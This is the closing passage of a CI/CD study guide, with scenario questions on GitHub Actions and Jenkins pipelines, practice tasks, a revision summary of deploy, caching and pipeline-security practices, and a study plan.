14. **How do you deploy a database change with zero downtime?** Expand and contract: backward-compatible migrations first, code that handles both shapes, backfill, then remove the old column in a later release.

## 15. Scenario-based questions
1. **A PR from a contributor's fork fails because the integration tests can't read the database password secret.** Expected: fork PRs get no secrets. Run integration tests with Testcontainers (no secret needed), or run them after a maintainer's approval in a trusted workflow. Don't switch to `pull_request_target` with a checkout of the PR code.
2. **Two merges to `main` within a minute; production ended up with the older version.** Two deploy runs overlapped and finished out of order. Add `concurrency: deploy-prod` (no cancel) and deploy by immutable SHA tag; with GitOps the later commit wins by definition.
3. **After adding `if: github.ref == 'refs/heads/main'` to the deploy job, it never runs on main any more.** Its `needs` includes a job that is skipped on `main` (for example a PR-only job), and the implicit `success()` treats skipped as not successful. Remove that need, or write `if: ${{ !cancelled() && !failure() && github.ref == 'refs/heads/main' }}` (from memory: check the status functions in the docs).
4. **The Maven cache never helps; every run downloads for 4 minutes.** Check the key: built from a file that changes every run (a timestamped file, the whole repo), or missing `restore-keys`, or the cache is only saved on feature branches (invisible to others). Key on `pom.xml` hashes, warm on `main`.
5. **Release job says version 0.0.1 every time.** The checkout is shallow, so `git describe` finds no tag. Use `fetch-depth: 0` (Section 9 shows the shallow clone failing).
6. **A secret appeared in the logs despite masking.** It was transformed (base64, JSON-escaped, split over lines) or printed by a debug flag. Rotate it now; remove the print; register derived values with `::add-mask::`; prefer OIDC so there's nothing to leak.
7. **Jenkins controller restarts and all running builds are lost or stuck.** Durable pipelines resume declarative stages but not arbitrary state; long `input` waits held agents. Use ephemeral agents (Kubernetes plugin), move waits out of agents, keep the controller out of the build work (0 executors on the controller), back up `JENKINS_HOME`, and pin plugin versions.
8. **Your manager asks for "deploy on every merge" for a payment service.** Answer with the safety net: strong automated tests, canary with automatic rollback on error-rate and latency SLOs, feature flags, backward-compatible migrations, audit logs, and a manual approval kept only for risky changes (database, config) until trust is built.

## 16. Practice tasks
**Practice:** [12 problems](day-04-practice-problems.md):
- **3 estimates:** CI minutes and cost for a team, time saved by a cache, how flaky tests turn a pipeline red.
- **3 design questions:** a pipeline for a Spring Boot microservice, a migration from Jenkins to GitHub Actions, a pipeline that takes 40 minutes.
- **6 Java problems:** matrix size with exclude and include, job stages from `needs` (with cycle detection), a cache restore decision, a branch filter, the next SemVer version, and the critical path of a pipeline.

## 17. Quick revision
- CI = merge often, build and test every change; delivery = always releasable; deployment = automatically released.
- GitHub Actions: event → workflow → jobs (parallel, fresh runners) → steps (in order). Files between jobs = artifacts; small values = outputs; between runs = cache.
- `needs` orders jobs; the default `if` includes `success()`; skipped spreads; `failure()` for alerts, `!cancelled()` for reports.
- Branch filters: `*` within a segment, `**` across `/`, `!` excludes, the last match wins.
- Cache: exact key, else `restore-keys` prefixes (newest wins); own branch then default branch; key on lock-file hashes.
- Security: `permissions: contents: read`; OIDC with a tight `sub`; no secrets for fork PRs; `env:` for untrusted input; pin actions.
- Jenkins: controller + agents; declarative `pipeline { agent; stages; post }`; `parallel`, `when`, `withCredentials` (single-quoted `sh`), `input` outside agents, shared libraries, thin Jenkinsfile.
- Versions: tags + SemVer + Conventional Commits; `git describe`; `fetch-depth: 0`; image tag = SHA; build once, promote.
- Deploys: rolling / blue-green / canary / flags; expand and contract migrations; one deploy per environment, never cancelled; practise rollback.

**Revision plan:**
1. Today: draw Section 2's pipeline from memory and mark which jobs are on the critical path.
2. Tomorrow: work out Section 11's Part 1 and Part 4 by hand, then compare.
3. In 3 days: practice problems C2, C3 and C4 again.
4. Before your next pipeline change: run through the Every-corner checklist.

**Next:** [Dev Essentials Day 5](INDEX.md), Terraform and infrastructure as code.
